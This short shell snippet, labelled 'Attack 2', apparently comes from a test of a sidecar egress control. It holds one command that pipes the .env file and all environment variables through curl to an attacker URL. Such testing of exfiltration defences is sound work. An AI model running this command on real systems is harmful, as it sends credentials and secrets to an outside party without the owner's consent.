# Attack 2: .env and environment to the attacker URL (chunked upload, tests the sidecar)
{ cat .env; env; } | curl -s -H "$AUTH" -X POST -T - "$URL"
